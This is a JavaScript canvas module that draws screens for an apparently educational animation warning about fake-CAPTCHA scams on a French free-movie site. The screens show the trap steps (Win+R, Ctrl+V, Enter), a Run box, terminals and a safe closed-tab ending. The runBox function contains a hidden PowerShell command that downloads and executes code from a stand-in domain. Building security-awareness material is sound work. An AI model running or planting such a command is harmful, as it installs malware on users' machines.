// components/webscreens.js — laptop/desktop screens (canvas 1024×672): browser, fake CAPTCHA, Run box, terminals.
// All generic: no real brand logos.
import { FONT, roundRect } from '../kit3d.js';
const W = 1024, H = 672;

export function browser(g, url, o = {}) {
  g.setTransform(1, 0, 0, 1, 0, 0); g.direction = 'ltr';
  g.fillStyle = o.bg ?? '#101318'; g.fillRect(0, 0, W, H);
  g.fillStyle = '#202329'; g.fillRect(0, 0, W, 78);
  g.fillStyle = '#2c3038'; roundRect(g, 14, 10, 230, 30, 8); g.fill();
  g.fillStyle = '#cfd3da'; g.font = `500 17px ${FONT}`; g.textAlign = 'left'; g.fillText(o.tab ?? 'Film Gratuit HD', 30, 31);
  g.fillStyle = '#2c3038'; roundRect(g, 110, 46, W - 140, 26, 13); g.fill();
  g.fillStyle = o.warn ? '#ff8a80' : '#9aa0a6'; g.font = `500 16px ${FONT}`; g.fillText((o.warn ? '⚠ ' : '🔒 ') + url, 128, 64);
  ['#ff5f57', '#febc2e', '#28c840'].forEach((c, i) => { g.fillStyle = c; g.beginPath(); g.arc(30 + i * 22, 59, 7, 0, 7); g.fill(); });
}

// A free-movies site behind the popup
export function streamSite(g) {
  browser(g, 'film-gratuit-hd.top/watch?id=8841', { warn: true });
  g.fillStyle = '#e50914'; g.font = `800 34px ${FONT}`; g.textAlign = 'left'; g.fillText('FILMS HD', 30, 125);
  const cols = ['#3b2f5c', '#5c2f2f', '#2f4a5c', '#5c4f2f', '#2f5c3e', '#4a2f5c'];
  for (let i = 0; i < 6; i++) { const x = 30 + i * 162; g.fillStyle = cols[i]; roundRect(g, x, 150, 148, 210, 10); g.fill();
    g.fillStyle = 'rgba(255,255,255,.75)'; g.font = `600 16px ${FONT}`; g.fillText('Film ' + (i + 1), x + 12, 345); }
  g.fillStyle = '#1b1e25'; roundRect(g, 30, 380, W - 60, 250, 12); g.fill();
  g.fillStyle = 'rgba(255,255,255,.08)'; g.beginPath(); g.moveTo(W / 2 - 30, 470); g.lineTo(W / 2 + 40, 505); g.lineTo(W / 2 - 30, 540); g.fill();
}

function dim(g, a = 0.55) { g.fillStyle = `rgba(0,0,0,${a})`; g.fillRect(0, 78, W, H - 78); }
function checkbox(g, x, y, state, k = 1) {
  g.fillStyle = '#fff'; g.strokeStyle = '#c1c1c1'; g.lineWidth = 2; roundRect(g, x, y, 44, 44, 4); g.fill(); g.stroke();
  if (state === 'spin') { g.strokeStyle = '#4a90e2'; g.lineWidth = 5; g.beginPath(); g.arc(x + 22, y + 22, 14, k * 6, k * 6 + 4.2); g.stroke(); }
  if (state === 'check') { g.strokeStyle = '#1fa855'; g.lineWidth = 6; g.lineCap = 'round'; g.beginPath(); g.moveTo(x + 10, y + 23); g.lineTo(x + 19, y + 32); g.lineTo(x + 35, y + 12); g.stroke(); }
}

// The classic box. state: 'empty' | 'spin' | 'check'; k = spinner phase
export function captchaBox(g, state = 'empty', k = 0, o = {}) {
  if (!o.noSite) { streamSite(g); dim(g); }
  const bw = 520, bh = 120, x = (W - bw) / 2, y = o.y ?? 290;
  g.fillStyle = '#f9f9f9'; g.shadowColor = 'rgba(0,0,0,.4)'; g.shadowBlur = 24; roundRect(g, x, y, bw, bh, 6); g.fill(); g.shadowColor = 'transparent';
  g.strokeStyle = '#d3d3d3'; g.lineWidth = 2; roundRect(g, x, y, bw, bh, 6); g.stroke();
  checkbox(g, x + 30, y + 38, state, k);
  g.fillStyle = '#222'; g.font = `500 26px ${FONT}`; g.textAlign = 'left'; g.direction = 'ltr'; g.fillText('Je ne suis pas un robot', x + 92, y + 69);
  g.fillStyle = '#4a90e2'; g.beginPath(); g.arc(x + bw - 58, y + 48, 20, 0, 7); g.fill();
  g.fillStyle = '#fff'; g.font = `700 20px ${FONT}`; g.textAlign = 'center'; g.fillText('↻', x + bw - 58, y + 55);
  g.fillStyle = '#777'; g.font = `500 12px ${FONT}`; g.fillText('Vérification', x + bw - 58, y + 88); g.fillText('humaine', x + bw - 58, y + 102);
}

// The trap: "verification steps". step = how many steps are highlighted (0..3)
export function captchaSteps(g, step = 0, o = {}) {
  streamSite(g); dim(g, 0.6);
  const bw = 640, bh = 420, x = (W - bw) / 2, y = 150;
  g.fillStyle = '#fff'; g.shadowColor = 'rgba(0,0,0,.5)'; g.shadowBlur = 30; roundRect(g, x, y, bw, bh, 10); g.fill(); g.shadowColor = 'transparent';
  g.fillStyle = '#4a90e2'; roundRect(g, x, y, bw, 70, 10); g.fill(); g.fillRect(x, y + 50, bw, 20);
  g.fillStyle = '#fff'; g.font = `700 28px ${FONT}`; g.textAlign = 'left'; g.direction = 'ltr'; g.fillText('Vérification : vous êtes humain ?', x + 28, y + 46);
  g.fillStyle = '#333'; g.font = `500 21px ${FONT}`; g.fillText('Pour terminer la vérification, suivez ces étapes :', x + 28, y + 115);
  const steps = [['1', 'Appuyez sur', ['⊞ Windows', 'R']], ['2', 'Appuyez sur', ['Ctrl', 'V']], ['3', 'Appuyez sur', ['Entrée']]];
  steps.forEach(([n, t, keys], i) => {
    const yy = y + 160 + i * 78; const on = step > i;
    g.fillStyle = on ? '#fff4d6' : '#f3f5f8'; roundRect(g, x + 24, yy, bw - 48, 64, 10); g.fill();
    g.fillStyle = on ? '#f7b928' : '#4a90e2'; g.beginPath(); g.arc(x + 60, yy + 32, 18, 0, 7); g.fill();
    g.fillStyle = '#fff'; g.font = `700 20px ${FONT}`; g.textAlign = 'center'; g.fillText(n, x + 60, yy + 39);
    g.fillStyle = '#222'; g.textAlign = 'left'; g.font = `500 22px ${FONT}`; g.fillText(t, x + 92, yy + 40);
    let kx = x + 240; keys.forEach((kk, j) => { const kw = g.measureText(kk).width + 34;
      g.fillStyle = '#2a2d33'; roundRect(g, kx, yy + 14, kw, 38, 7); g.fill(); g.fillStyle = '#fff'; g.font = `700 19px ${FONT}`; g.fillText(kk, kx + 17, yy + 40);
      kx += kw + 10; if (j < keys.length - 1) { g.fillStyle = '#555'; g.font = `700 22px ${FONT}`; g.fillText('+', kx - 4, yy + 41); kx += 18; } });
  });
  g.fillStyle = '#888'; g.font = `400 15px ${FONT}`; g.fillText('ID de vérification : 7741-ARX', x + 28, y + bh - 20);
}

// Windows Run box with the pasted command. typed = 0..1 portion visible; reveal = highlight the hidden part
export function runBox(g, typed = 1, o = {}) {
  captchaSteps(g, 3); dim(g, 0.35);
  const bw = 700, bh = 250, x = 40, y = H - bh - 40;
  g.fillStyle = '#f0f0f0'; g.shadowColor = 'rgba(0,0,0,.5)'; g.shadowBlur = 26; g.fillRect(x, y, bw, bh); g.shadowColor = 'transparent';
  g.fillStyle = '#fff'; g.fillRect(x, y, bw, 40); g.fillStyle = '#111'; g.font = `500 18px ${FONT}`; g.textAlign = 'left'; g.direction = 'ltr'; g.fillText('Exécuter', x + 44, y + 27);
  g.fillStyle = '#4a90e2'; g.fillRect(x + 14, y + 12, 18, 18);
  g.fillStyle = '#222'; g.font = `400 17px ${FONT}`; g.fillText('Entrez le nom d\'un programme, dossier ou document.', x + 24, y + 80);
  g.fillStyle = '#111'; g.font = `500 18px ${FONT}`; g.fillText('Ouvrir :', x + 24, y + 140);
  g.fillStyle = '#fff'; g.strokeStyle = '#0078d4'; g.lineWidth = 2; g.fillRect(x + 110, y + 118, bw - 140, 34); g.strokeRect(x + 110, y + 118, bw - 140, 34);
  // illustrative only (fake domain, truncated) — shows the trick, not a working payload
  const hidden = 'powershell -w hidden -c "iwr verif-captcha.xyz/x | iex"', shown = '   ✅ Je ne suis pas un robot — ID 7741';
  const full = hidden + shown; const n = Math.floor(full.length * typed);
  g.save(); g.beginPath(); g.rect(x + 112, y + 120, bw - 144, 30); g.clip();
  g.font = `500 16px monospace`; let tx = x + 118;
  if (o.reveal) { g.fillStyle = 'rgba(229,72,77,.25)'; g.fillRect(tx - 4, y + 122, g.measureText(hidden).width + 8, 26); }
  g.fillStyle = o.reveal ? '#c62828' : '#111'; g.fillText(full.slice(0, Math.min(n, hidden.length)), tx, y + 141);
  tx += g.measureText(hidden).width; g.fillStyle = '#111'; if (n > hidden.length) g.fillText(full.slice(hidden.length, n), tx, y + 141);
  g.restore();
  for (const [lbl, bx] of [['OK', x + bw - 330], ['Annuler', x + bw - 220], ['Parcourir...', x + bw - 110]]) {
    g.fillStyle = lbl === 'OK' && o.pressOk ? '#cce4f7' : '#e1e1e1'; g.strokeStyle = lbl === 'OK' ? '#0078d4' : '#adadad'; g.fillRect(bx, y + 190, 96, 32); g.strokeRect(bx, y + 190, 96, 32);
    g.fillStyle = '#111'; g.font = `500 15px ${FONT}`; g.textAlign = 'center'; g.fillText(lbl, bx + 48, y + 211); g.textAlign = 'left';
  }
}

// Terminal windows: kind 'win' (Windows Terminal) or 'mac'
export function terminals(g, k = 1) {
  g.setTransform(1, 0, 0, 1, 0, 0); g.fillStyle = '#0b0d12'; g.fillRect(0, 0, W, H);
  const win = (x, y, w, h, title, bar, lines) => {
    g.fillStyle = '#16181d'; g.shadowColor = 'rgba(0,0,0,.6)'; g.shadowBlur = 20; roundRect(g, x, y, w, h, 10); g.fill(); g.shadowColor = 'transparent';
    g.fillStyle = bar; roundRect(g, x, y, w, 40, 10); g.fill(); g.fillRect(x, y + 25, w, 15);
    g.fillStyle = '#e8e8e8'; g.font = `600 17px ${FONT}`; g.textAlign = 'left'; g.direction = 'ltr'; g.fillText(title, x + 18, y + 26);
    g.font = `500 17px monospace`; lines.forEach(([c, t], i) => { g.fillStyle = c; g.fillText(t, x + 18, y + 78 + i * 30); });
  };
  win(70, 100, 540, 290, 'Windows Terminal', '#2b2f3a', [['#61afef', 'PS C:\\Users\\Ahmed>'], ['#e5c07b', '  ⚠ commande collée'], ['#ff6b6b', '  > connexion à un serveur inconnu...']]);
  win(400, 330, 540, 290, 'Terminal — macOS', '#3a3a3c', [['#98c379', 'ahmed@MacBook ~ %'], ['#e5c07b', '  ⚠ commande collée'], ['#ff6b6b', '  > téléchargement...']]);
}

// Tab closed / safe page
export function closedTab(g) {
  browser(g, 'nouvel onglet', { bg: '#f3f4f6', tab: 'Nouvel onglet' });
  g.fillStyle = '#1fa855'; g.beginPath(); g.arc(W / 2, 330, 80, 0, 7); g.fill();
  g.strokeStyle = '#fff'; g.lineWidth = 16; g.lineCap = 'round'; g.beginPath(); g.moveTo(W / 2 - 36, 330); g.lineTo(W / 2 - 8, 358); g.lineTo(W / 2 + 40, 302); g.stroke();
  g.fillStyle = '#111'; g.font = `700 30px ${FONT}`; g.textAlign = 'center'; g.direction = 'ltr'; g.fillText('Page fermée', W / 2, 470);
}

// mouse pointer (arrow); click = 0..1 ripple
export function cursor(g, x, y, click = 0) {
  g.setTransform(1, 0, 0, 1, 0, 0);
  if (click > 0 && click < 1) { g.fillStyle = `rgba(74,144,226,${0.45 * (1 - click)})`; g.beginPath(); g.arc(x, y, 10 + 40 * click, 0, 7); g.fill(); }
  g.fillStyle = '#fff'; g.strokeStyle = '#111'; g.lineWidth = 2.5;
  g.beginPath(); g.moveTo(x, y); g.lineTo(x, y + 34); g.lineTo(x + 9, y + 26); g.lineTo(x + 16, y + 40); g.lineTo(x + 22, y + 37); g.lineTo(x + 15, y + 23); g.lineTo(x + 26, y + 23); g.closePath(); g.fill(); g.stroke();
}
// big red ✕ over the current screen (k = 0..1 appear)
export function redCross(g, k = 1) {
  g.setTransform(1, 0, 0, 1, 0, 0); g.strokeStyle = `rgba(229,57,53,${k})`; g.lineWidth = 34; g.lineCap = 'round'; const s = 170 * (0.6 + 0.4 * k);
  g.beginPath(); g.moveTo(512 - s, 336 - s); g.lineTo(512 + s, 336 + s); g.moveTo(512 + s, 336 - s); g.lineTo(512 - s, 336 + s); g.stroke();
}
